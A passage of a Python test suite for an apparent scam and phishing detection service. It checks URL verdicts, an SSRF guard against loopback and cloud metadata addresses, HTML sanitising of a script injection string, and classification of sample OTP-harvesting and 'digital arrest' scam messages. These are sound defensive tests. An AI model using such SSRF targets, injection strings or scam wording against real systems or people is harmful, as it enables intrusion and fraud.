            "Internship/job share for Data Engineering Intern at Philips (batches: 2026 / 2027) "
            "with an official ATS portal link; verify job ID on the careers page.",
        )

        for key in (
            "credential_request",
            "otp_request",
            "upi_pin_request",
            "account_suspension",
            "urgency",
            "payment_demand",
        ):
            self.assertEqual(body["evidence"][key]["status"], "NOT_DETECTED", msg=key)

        self.assertFalse(
            any("BRAND_IMPERSONATION" in str(f) for f in body.get("lexical_flags", []))
        )

    def test_l7_atoz_amazon_non_standard_brand_domain_consistency(self) -> None:
        url = "https://atoz.amazon/jobs/job/10627794?source=KrishanKumarLinkedin"
        resp = self.client.post("/api/scan/url-matter", json={"text": url, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        # Single source of truth: no SAFE + DO_NOT_OPEN / BRAND_IMPERSONATION split
        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertEqual(body["ui_verdict"], "VERIFY_FIRST")
        self.assertEqual(body["risk_level"], "LOW_RISK")
        self.assertEqual(body["detected_trap_type"], "non_standard_brand_domain")
        self.assertTrue(12.0 <= float(body["risk_score"]) <= 20.0, msg=f"Got {body['risk_score']}")
        self.assertNotEqual(body["ui_verdict"], "SAFE")

        # URL Inspector & Destination Preview stay internally consistent
        self.assertTrue(body["extracted_urls"])
        u0 = body["extracted_urls"][0]
        self.assertNotEqual(u0["verdict"], "SCAM_TRAP")
        self.assertIn("NON_STANDARD_BRAND_DOMAIN", u0.get("lexical_flags", []))
        self.assertFalse(any("BRAND_IMPERSONATION" in str(f) for f in u0.get("lexical_flags", [])))
        self.assertFalse(any("BRAND_IMPERSONATION" in str(f) for f in body.get("lexical_flags", [])))
        preview = u0["destination_preview"]
        self.assertEqual(preview["open_safety"], "VERIFY_FIRST")
        self.assertNotEqual(preview["open_safety"], "DO_NOT_OPEN")

        # Matching recommendation without 1930 fraud contradiction
        recs_joined = " ".join(body.get("recommendations", []))
        self.assertIn(
            "Verify this link directly on the company's official careers portal before entering details.",
            recs_joined,
        )
        self.assertNotIn("Report fraud on Chakshu", recs_joined)

    def test_m1_live_metadata_ssrf_blocking_initial_and_redirect_hop(self) -> None:
        _LIVE_META_CACHE.clear()
        for blocked_url in (
            "http://127.0.0.1:8000",
            "http://169.254.169.254/latest/meta-data/",
            "http://10.0.0.5/secret",
            "http://[::1]:8000/admin",
        ):
            meta = inspect_live_url_metadata(blocked_url, use_cache=False)
            self.assertEqual(meta["fetch_status"], "SSRF_BLOCKED", msg=blocked_url)
            self.assertEqual(meta["source"], "HOST_PATH_RULE", msg=blocked_url)
            self.assertIsNone(meta["page_title"], msg=blocked_url)

        # Redirect hop targeting 169.254.169.254 must be blocked before making second request
        import httpx  # type: ignore

        calls = []

        class _FakeResp:
            def __init__(self, status_code: int, headers: dict, chunks: list[bytes]):
                self.status_code = status_code
                self.headers = headers
                self._chunks = chunks

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter(self._chunks)

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                calls.append(url)
                return _FakeResp(
                    302, {"location": "http://169.254.169.254/latest/meta-data/"}, []
                )

        with mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]), mock.patch.object(
            httpx, "Client", _FakeClient
        ):
            hop_meta = inspect_live_url_metadata(
                "https://redirector-ssrf-test.example.org/start", use_cache=False
            )
        self.assertEqual(len(calls), 1)
        self.assertEqual(hop_meta["fetch_status"], "SSRF_BLOCKED")
        self.assertEqual(hop_meta["redirect_hops"], ["https://redirector-ssrf-test.example.org/start"])

    def test_m2_redirect_chain_extraction_and_cross_domain_flagging(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        class _FakeResp:
            def __init__(self, status_code: int, headers: dict, chunks: list[bytes]):
                self.status_code = status_code
                self.headers = headers
                self._chunks = chunks

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter(self._chunks)

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                if "bit.ly" in url:
                    return _FakeResp(302, {"location": "https://sbi-kyc-update.xyz/login"}, [])
                return _FakeResp(
                    200,
                    {"content-type": "text/html; charset=utf-8"},
                    [b"<html><head><title>SBI KYC Login Portal</title></head><body>Hi</body></html>"],
                )

        offline_rep = UrlReputationClient(cache_db_path=":memory:", enable_remote=False)
        eng = UrlEntropyEngine(
            whois_timeout_sec=0.5, enable_whois=False, enable_reputation=True, reputation_client=offline_rep
        )
        with mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]), mock.patch.object(
            httpx, "Client", _FakeClient
        ):
            meta = eng.analyze(url="https://bit.ly/3fakeKyc")

        item = meta["urls_analyzed"][0]
        lm = item["live_metadata"]
        self.assertEqual(lm["fetch_status"], "OK")
        self.assertEqual(lm["http_status"], 200)
        self.assertEqual(lm["redirect_hops"], ["https://bit.ly/3fakeKyc"])
        self.assertEqual(lm["final_url"], "https://sbi-kyc-update.xyz/login")
        self.assertTrue(lm["cross_domain_redirect"])
        self.assertEqual(lm["page_title"], "SBI KYC Login Portal")
        self.assertTrue(any("CROSS_DOMAIN_REDIRECT" in f for f in item["lexical_flags"]))
        self.assertEqual(item["url_classification"], "MALICIOUS")
        self.assertEqual(item["destination_preview"]["source"], "LIVE_METADATA")
        self.assertEqual(item["destination_preview"]["page_title"], "SBI KYC Login Portal")

    def test_m3_sanitized_title_meta_description_50kb_cap_and_ttl_cache(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        long_title = "Careers <b>at</b> Philips &amp; Co \n " + ("Engineering " * 15)
        long_desc = "<script>alert(1)</script>Apply for <i>Data</i> Engineering Intern\n" + ("Details " * 35)
        html_prefix = (
            f"<html><head><title>{long_title}</title>"
            f'<meta content="{long_desc}" name="description">'
            "</head><body>"
        ).encode("utf-8")
        big_chunks = [html_prefix] + [b"A" * 16384 for _ in range(6)]  # > 96KB total stream
        chunks_yielded = []
        stream_calls = 0

        class _FakeResp:
            status_code = 200
            headers = {"content-type": "text/html; charset=utf-8"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                for ch in big_chunks:
                    chunks_yielded.append(len(ch))
                    yield ch

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                nonlocal stream_calls
                stream_calls += 1
                return _FakeResp()

        with mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]), mock.patch.object(
            httpx, "Client", _FakeClient
        ):
            m1 = inspect_live_url_metadata(
                "https://careers-cap-test.example.org/jobs?utm_source=linkedin",
                use_cache=True,
            )
            # Second call with different utm_source must hit TTL cache
            m2 = inspect_live_url_metadata(
                "https://careers-cap-test.example.org/jobs?utm_source=whatsapp",
                use_cache=True,
            )

        self.assertEqual(stream_calls, 1)
        self.assertEqual(m1["fetch_status"], "OK")
        self.assertEqual(m1["source"], "LIVE_METADATA")
        self.assertIsNotNone(m1["page_title"])
        self.assertLessEqual(len(m1["page_title"]), 120)
        self.assertNotIn("<b>", m1["page_title"])
        self.assertNotIn("\n", m1["page_title"])
        self.assertIn("Philips & Co", m1["page_title"])
        self.assertIsNotNone(m1["meta_description"])
        self.assertLessEqual(len(m1["meta_description"]), 200)
        self.assertNotIn("<script>", m1["meta_description"])
        # Stopped streaming after <= 4 chunks (~50KB cap) instead of reading all 7 chunks
        self.assertLessEqual(len(chunks_yielded), 5)
        self.assertEqual(m2["page_title"], m1["page_title"])

    def test_m4_timeout_and_offline_graceful_fallback(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        class _TimeoutClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                raise httpx.ReadTimeout("timed out reading headers")

        with mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]), mock.patch.object(
            httpx, "Client", _TimeoutClient
        ):
            t_meta = inspect_live_url_metadata(
                "https://slow-timeout-test.example.org/path", use_cache=False
            )
        self.assertEqual(t_meta["fetch_status"], "TIMEOUT")
        self.assertEqual(t_meta["source"], "HOST_PATH_RULE")
        self.assertIsNone(t_meta["page_title"])

        with mock.patch("socket.getaddrinfo", side_effect=OSError("offline dns error")):
            off_meta = inspect_live_url_metadata(
                "https://offline-dns-test.example.org/path", use_cache=False
            )
        self.assertEqual(off_meta["fetch_status"], "UNAVAILABLE")
        self.assertEqual(off_meta["source"], "HOST_PATH_RULE")
        self.assertIsNone(off_meta["page_title"])
        self.assertTrue(bool(off_meta["reason"]))

    def test_n1_nat64_embedded_ipv4_ssrf_validation(self) -> None:
        _LIVE_META_CACHE.clear()
        # Public embedded IPv4: 64:ff9b::4045:1827 -> 64.69.24.39 (Allowed)
        with mock.patch(
            "socket.getaddrinfo",
            return_value=[(23, 1, 6, "", ("64:ff9b::4045:1827", 0, 0, 0))],
        ):
            allowed, reason = is_safe_public_target("https://careers.zebra.com/jobs")
        self.assertTrue(allowed, msg=reason)

        # Private/loopback/link-local embedded IPv4 in NAT64 must remain BLOCKED
        for nat64_blocked in (
            "64:ff9b::7f00:1",     # 127.0.0.1
            "64:ff9b::a9fe:a9fe",  # 169.254.169.254
        ):
            with mock.patch(
                "socket.getaddrinfo",
                return_value=[(23, 1, 6, "", (nat64_blocked, 0, 0, 0))],
            ):
                allowed_b, _ = is_safe_public_target("https://nat64-ssrf-probe.org/")
                self.assertFalse(allowed_b, msg=f"NAT64 should block {nat64_blocked}")
                meta_b = inspect_live_url_metadata(
                    "https://nat64-ssrf-probe.org/", use_cache=False
                )
                self.assertEqual(meta_b["fetch_status"], "SSRF_BLOCKED")

    def test_n2_ats_role_strips_batch_suffix_and_syncs_url_status(self) -> None:
        msg = (
            "Zebra is hiring for Software Engineering Intern Batch (Batches: 2026). "
            "Apply on portal: https://zebra.eightfold.ai/careers/job/9911"
        )
        with mock.patch.dict("os.environ", {"KAVACHNET_DISABLE_LIVE_METADATA": "1"}):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertEqual(body["detected_trap_type"], "verified_ats_job_link")
        self.assertEqual(body["url_classification"], "ATS_PORTAL")
        self.assertEqual(body["extracted_urls"][0]["verdict"], "ATS_PORTAL")
        self.assertEqual(body["extracted_urls"][0]["url_classification"], "ATS_PORTAL")
        self.assertIn("Software Engineering Intern at Zebra", body["summary"])
        self.assertNotIn("Intern Batch at Zebra", body["summary"])
        joined_ev = " ".join(body.get("detected_evidence", []))
        self.assertNotIn(
            "ATS-hosted recruiting portal (zebra.eightfold.ai): ATS-hosted recruiting portal",
            joined_ev,
        )
        self.assertIn("zebra.eightfold.ai -> eightfold.ai", joined_ev)

    def test_o1_meta_description_word_boundary_truncation(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        desc_text = (
            "Join our AI and machine learning engineering team working on distributed search, "
            "cloud computing, microservices, computer vision, generative AI systems, API gateways, "
            "databases, and NLP fundamentals across large scale multi-modal pipelines with mentorship."
        )
        html_bytes = (
            f'<html><head><title>Job Opening</title><meta name="description" content="{desc_text}"></head></html>'
        ).encode("utf-8")

        class _FakeResp:
            status_code = 200
            headers = {"content-type": "text/html; charset=utf-8"}

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                yield html_bytes

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                return _FakeResp()

        with mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]), mock.patch.object(
            httpx, "Client", _FakeClient
        ):
            meta = inspect_live_url_metadata(
                "https://word-boundary-test.example.org/job", use_cache=False
            )

        desc = meta["meta_description"]
        self.assertIsNotNone(desc)
        self.assertLessEqual(len(desc), 200)
        self.assertTrue(desc.endswith("..."))
        self.assertNotIn("fundament...", desc)

    def test_p1_allowlisted_official_domain_with_ambiguous_account_details_text(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        class _FakeResp:
            def __init__(self, status_code: int, headers: dict, chunks: list[bytes]):
                self.status_code = status_code
                self.headers = headers
                self._chunks = chunks

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter(self._chunks)

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                if url == "https://www.amazon.in/wa_sm":
                    return _FakeResp(302, {"location": "https://www.amazon.in/gp/help/customer"}, [])
                return _FakeResp(
                    200,
                    {"content-type": "text/html; charset=utf-8"},
                    [
                        b'<html><head><title>Amazon.in</title>'
                        b'<meta name="description" content="Amazon.in Official Online Store."></head></html>'
                    ],
                )

        msg = "Review your account details update at https://www.amazon.in/wa_sm"
        with mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]), mock.patch.object(
            httpx, "Client", _FakeClient
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})

        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertNotEqual(body["url_classification"], "UNKNOWN")
        self.assertEqual(body["url_classification"], "BENIGN")
        self.assertNotEqual(body["detected_trap_type"], "unverified_unknown_domain")
        self.assertEqual(body["detected_trap_type"], "verified_domain_review_text")
        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertIn("verified official domain (www.amazon.in)", body["summary"])
        self.assertIn("account details", body["summary"])

        joined_all = (
            body.get("reality_check", "")
            + " "
            + " ".join(body.get("general_risk_indicators", []))
            + " "
            + " ".join(body.get("recommendations", []))
        )
        self.assertNotIn("Absence of known threat-intel hits", joined_all)
        self.assertNotIn("Verify domain ownership", joined_all)

        # Same-host redirect on www.amazon.in must NOT flag cross_domain_redirect
        u0 = body["extracted_urls"][0]
        self.assertEqual(u0["verdict"], "SAFE")
        self.assertFalse(u0["live_metadata"]["cross_domain_redirect"])
        hops_and_final = [
            "www.amazon.in" if "www.amazon.in" in u else u
            for u in [*u0["live_metadata"]["redirect_hops"], u0["live_metadata"]["final_url"]]
        ]
        self.assertEqual(len(set(hops_and_final)), 1)

    def test_q1_hackerrank_plus_today_not_flagged_or_downgraded(self) -> None:
        msg = "Complete your assessment today at https://www.hackerrank.com/3rd-year-coding-assessment-9"
        with mock.patch.dict("os.environ", {"KAVACHNET_DISABLE_LIVE_METADATA": "1"}):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)
        self.assertEqual(body["url_classification"], "BENIGN")
        self.assertNotEqual(body["detected_trap_type"], "unverified_unknown_domain")
        self.assertEqual(body["evidence"]["urgency"]["status"], "NOT_DETECTED")
        self.assertEqual(body["verdict"], "SAFE")
        self.assertIn("VERIFIED_OFFICIAL_DOMAIN", body.get("lexical_flags", []))

    def test_q2_same_owner_forms_gle_to_docs_google_no_cross_domain_penalty(self) -> None:
        _LIVE_META_CACHE.clear()
        import httpx  # type: ignore

        class _FakeResp:
            def __init__(self, status_code: int, headers: dict, chunks: list[bytes]):
                self.status_code = status_code
                self.headers = headers
                self._chunks = chunks

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def iter_bytes(self):
                return iter(self._chunks)

        class _FakeClient:
            def __init__(self, *args, **kwargs):
                pass

            def __enter__(self):
                return self

            def __exit__(self, *args):
                return False

            def stream(self, method: str, url: str, **kwargs):
                if "forms.gle" in url:
                    return _FakeResp(
                        302, {"location": "https://docs.google.com/forms/d/e/1FAIpQLSdTest/viewform"}, []
                    )
                return _FakeResp(
                    200,
                    {"content-type": "text/html; charset=utf-8"},
                    [b"<html><head><title>Google Forms Registration</title></head></html>"],
                )

        offline_rep = UrlReputationClient(cache_db_path=":memory:", enable_remote=False)
        eng = UrlEntropyEngine(
            whois_timeout_sec=0.5, enable_whois=False, enable_reputation=True, reputation_client=offline_rep
        )
        with mock.patch("socket.getaddrinfo", return_value=[(2, 1, 6, "", ("93.184.216.34", 0))]), mock.patch.object(
            httpx, "Client", _FakeClient
        ):
            meta = eng.analyze(url="https://forms.gle/P5LgtPZEpkM5ZK377")

        item = meta["urls_analyzed"][0]
        self.assertFalse(item["live_metadata"]["cross_domain_redirect"])
        self.assertIn("OFFICIAL_SHORTENER_REDIRECT", item["lexical_flags"])
        self.assertFalse(any("CROSS_DOMAIN_REDIRECT" in f for f in item["lexical_flags"]))
        self.assertNotEqual(item["url_classification"], "SUSPICIOUS")
        self.assertNotEqual(item["url_classification"], "MALICIOUS")

    def test_q3_likely_careers_portal_label_when_offline(self) -> None:
        with mock.patch.dict("os.environ", {"KAVACHNET_DISABLE_LIVE_METADATA": "1"}):
            resp = self.client.post(
                "/api/scan/url-matter",
                json={"text": "Apply on https://careers.globalcorp-sample.org/searchjobs/intern", "url": ""},
            )
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertEqual(body["detected_trap_type"], "likely_careers_portal")
        self.assertIn("LIKELY_CAREERS_PORTAL", body.get("lexical_flags", []))
        self.assertNotIn("INSUFFICIENT_REPUTATION_DATA", body.get("lexical_flags", []))

    def test_q4_active_learning_duplicate_update_cache_invalidation_and_rescore(self) -> None:
        sample_url = "https://regression-unit-test-rescore-portal.example/event"
        with self._isolated_url_matter_env():
            # First train adds new sample
            t1 = train_on_url_matter_feedback(
                text=sample_url, label=0, trap_type="safe_official_resource"
            )
            self.assertTrue(t1["sample_added"])
            self.assertFalse(t1["sample_updated"])
            total_after_add = t1["metrics"]["total_samples"]

            # Seed cache entry for this URL, then retrain SAME sample (duplicate update)
            url_reputation_client._cache_set(sample_url, {"dummy": True})
            t2 = self.client.post(
                "/api/ml/train-url-matter",
                json={"text": sample_url, "label": 0, "trap_type": "safe_official_resource"},
            ).json()
            self.assertTrue(t2["sample_updated"])
            self.assertFalse(t2["sample_added"])
            self.assertIn(
                f"Updated existing sample ({total_after_add} total). Input re-scored.",
                t2["training_message"],
            )
            self.assertIsNone(url_reputation_client._cache_get(sample_url))

            # Immediate re-score must return SAFE/BENIGN across top verdict, URL Inspector, and open_safety
            after = self.client.post("/api/scan/url-matter", json={"text": sample_url, "url": ""}).json()
            self.assertEqual(after["verdict"], "SAFE")
            self.assertEqual(after["url_classification"], "BENIGN")
            u0 = after["extracted_urls"][0]
            self.assertEqual(u0["verdict"], "SAFE")
            self.assertEqual(u0["destination_preview"]["open_safety"], "SAFE_TO_OPEN")
            self.assertNotIn("INSUFFICIENT_REPUTATION_DATA", u0.get("lexical_flags", []))

    def test_r1_message_only_indicator_audit_downgrade_no_url_consistency(self) -> None:
        msg = "Hello sir your courier tracking reference id 8842 is pending at depot office check status"
        fake_probs = mock.MagicMock()
        fake_probs.predict_proba.return_value = [[0.10, 0.90]]

        with mock.patch.object(url_matter_classifier, "pipeline", fake_probs), mock.patch.object(
            url_matter_classifier, "find_user_feedback_match", return_value=None
        ), mock.patch.object(
            url_matter_classifier, "detect_trap_type", return_value="qr_otp_payment_trap"
        ), mock.patch.object(
            url_matter_classifier, "_extract_learned_signals", return_value=["courier", "pending"]
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})

        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["url_status"], "NO_URL")
        self.assertEqual(body["url_classification"], "NO_URL")
        self.assertEqual(body["detected_trap_type"], "unconfirmed_ml_review")
        self.assertNotEqual(body["detected_trap_type"], "qr_otp_payment_trap")
        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertEqual(body["review_status"], "NEEDS_VERIFICATION")
        self.assertIn(
            "no explicit OTP, UPI PIN, QR, payment, urgency, or threat indicators were found",
            body["summary"],
        )

        advice_text = (
            " ".join(body.get("recommendations", []))
            + " "
            + " ".join(body.get("general_risk_indicators", []))
        ).lower()
        self.assertNotIn("verify domain ownership", advice_text)
        self.assertNotIn("unencrypted http", advice_text)
        self.assertNotIn("https ownership", advice_text)

    def test_s1_standalone_urgency_immediately_no_url_capped_and_no_link_advice(self) -> None:
        msg = "Please complete the formality immediately as discussed."
        fake_probs = mock.MagicMock()
        fake_probs.predict_proba.return_value = [[0.05, 0.95]]

        with mock.patch.object(url_matter_classifier, "pipeline", fake_probs), mock.patch.object(
            url_matter_classifier, "find_user_feedback_match", return_value=None
        ), mock.patch.object(
            url_matter_classifier, "_extract_learned_signals", return_value=["immediately"]
        ):
            resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})

        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["url_status"], "NO_URL")
        self.assertEqual(body["url_classification"], "NO_URL")
        self.assertNotEqual(body["detected_trap_type"], "lookalike_redirect_phishing")
        self.assertEqual(body["detected_trap_type"], "urgency_only_review")
        self.assertEqual(body["verdict"], "VERIFY_FIRST")
        self.assertEqual(body["ui_verdict"], "VERIFY_FIRST")
        self.assertLess(float(body["risk_score"]), 50.0)
        self.assertIn(
            "ML flagged urgency wording ('immediately'), but no link, OTP, UPI PIN, credential, payment, or threat indicators were found.",
            body["summary"],
        )

        recs_joined = " ".join(body.get("recommendations", [])).lower()
        self.assertNotIn("do not open the link", recs_joined)
        self.assertNotIn("verify domain ownership", recs_joined)

    def test_t1_no_url_sbi_otp_rs10_payment_and_evidence_dedup(self) -> None:
        msg = (
            "URGENT SBI Alert: Your account will be blocked today. "
            "Share OTP and Pay Rs. 10 verification fee immediately to keep access active."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["url_status"], "NO_URL")
        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")
        self.assertNotEqual(body["detected_trap_type"], "lookalike_redirect_phishing")

        ev = body["evidence"]
        self.assertEqual(ev["otp_request"]["status"], "DETECTED")
        self.assertEqual(ev["credential_request"]["status"], "DETECTED")
        self.assertEqual(ev["payment_demand"]["status"], "DETECTED")
        self.assertEqual(ev["bank_impersonation"]["status"], "DETECTED")
        self.assertIn("SBI", ev["bank_impersonation"]["evidence"])
        self.assertTrue(
            "rs. 10" in ev["payment_demand"]["evidence"].lower()
            or "verification fee" in ev["payment_demand"]["evidence"].lower()
        )

        # Credential request & OTP request sharing exact phrase ("share OTP") must NOT produce duplicate bullets
        share_otp_bullets = [
            line for line in body["detected_evidence"] if '"share otp"' in line.lower()
        ]
        self.assertEqual(len(share_otp_bullets), 1, msg=body["detected_evidence"])

    def test_u1_protective_otp_warning_classified_safe(self) -> None:
        msg = (
            "Bank Security Alert: Banks do not ask for your OTP, CVV, or UPI PIN. "
            "Your OTP and PIN should never be shared with anyone on phone calls or SMS."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertLessEqual(float(body["scam_probability"]), 0.14)
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["upi_pin_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")

    def test_u2_educational_credential_safety_message_classified_safe(self) -> None:
        msg = (
            "Cyber safety guide: An OTP, CVV, and banking password are strictly confidential "
            "and meant only to protect your account. Scammers often try to steal your OTP by "
            "creating urgent panic, so avoid sharing them with anyone."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertLessEqual(float(body["scam_probability"]), 0.14)
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["urgency"]["status"], "NOT_DETECTED")

    def test_u3_explicit_otp_harvesting_request_high_risk(self) -> None:
        msg = (
            "Urgent verification notice: We need your 6-digit OTP and netbanking password "
            "right now to avoid account closure."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")

    def test_u4_telugu_english_protective_warning_classified_safe(self) -> None:
        msg = (
            "Jagratta: Mee OTP, UPI PIN, mariyu banking password evariki cheppakandi or share cheyakandi. "
            "Bank vallu eppudu OTP adagaru."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SAFE")
        self.assertEqual(body["ui_verdict"], "SAFE")
        self.assertLessEqual(float(body["scam_probability"]), 0.14)
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["otp_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["upi_pin_request"]["status"], "NOT_DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "NOT_DETECTED")

    def test_u5_mixed_language_credential_harvesting_high_risk(self) -> None:
        msg = (
            "Don't delay! Mee SBI account block avutundi, ventane mee OTP mariyu "
            "banking password cheppandi leda UPI PIN enter cheyandi."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["evidence"]["otp_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["upi_pin_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["credential_request"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["account_suspension"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["urgency"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["safety_warning"]["status"], "NOT_DETECTED")
        self.assertEqual(body["detected_trap_type"], "otp_credential_scam")

    def test_v1_digital_arrest_impersonation_with_fabricated_investigation_threat(self) -> None:
        msg = (
            "CBI Special Branch notice: Your Aadhaar is linked to an illegal FedEx narcotics parcel "
            "and PMLA money laundering case. A non-bailable arrest warrant is issued. "
            "Stay on Skype video call under Digital Arrest surveillance and do not inform family."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["detected_trap_type"], "digital_arrest_impersonation")
        self.assertNotEqual(body["detected_trap_type"], "qr_otp_payment_trap")
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "DETECTED")
        self.assertTrue(
            any("digital arrest / warrant extortion" in d.lower() for d in body["detected_evidence"]),
            msg=body["detected_evidence"],
        )

    def test_v2_authority_impersonation_demanding_money(self) -> None:
        msg = (
            "Enforcement Directorate (ED) urgent notice: Supreme Court investigation has flagged "
            "your bank accounts for freeze. Transfer Rs. 50,000 verification amount to official RBI "
            "escrow account immediately to clear your name and avoid arrest."
        )
        resp = self.client.post("/api/scan/url-matter", json={"text": msg, "url": ""})
        self.assertEqual(resp.status_code, 200)
        body = resp.json()
        self._assert_structured_evidence(body)

        self.assertEqual(body["verdict"], "SCAM_TRAP")
        self.assertEqual(body["ui_verdict"], "CRITICAL SCAM")
        self.assertGreaterEqual(float(body["scam_probability"]), 0.84)
        self.assertEqual(body["detected_trap_type"], "digital_arrest_impersonation")
        self.assertEqual(body["evidence"]["payment_demand"]["status"], "DETECTED")
        self.assertEqual(body["evidence"]["bank_impersonation"]["status"], "DETECTED")

    def test_v3_educational_awareness_about_digital_arrest_safe(self) -> None:
        msg = (
            "Cyber Safety Awareness: Indian Police, CBI, Enforcement Directorate, and Courts "
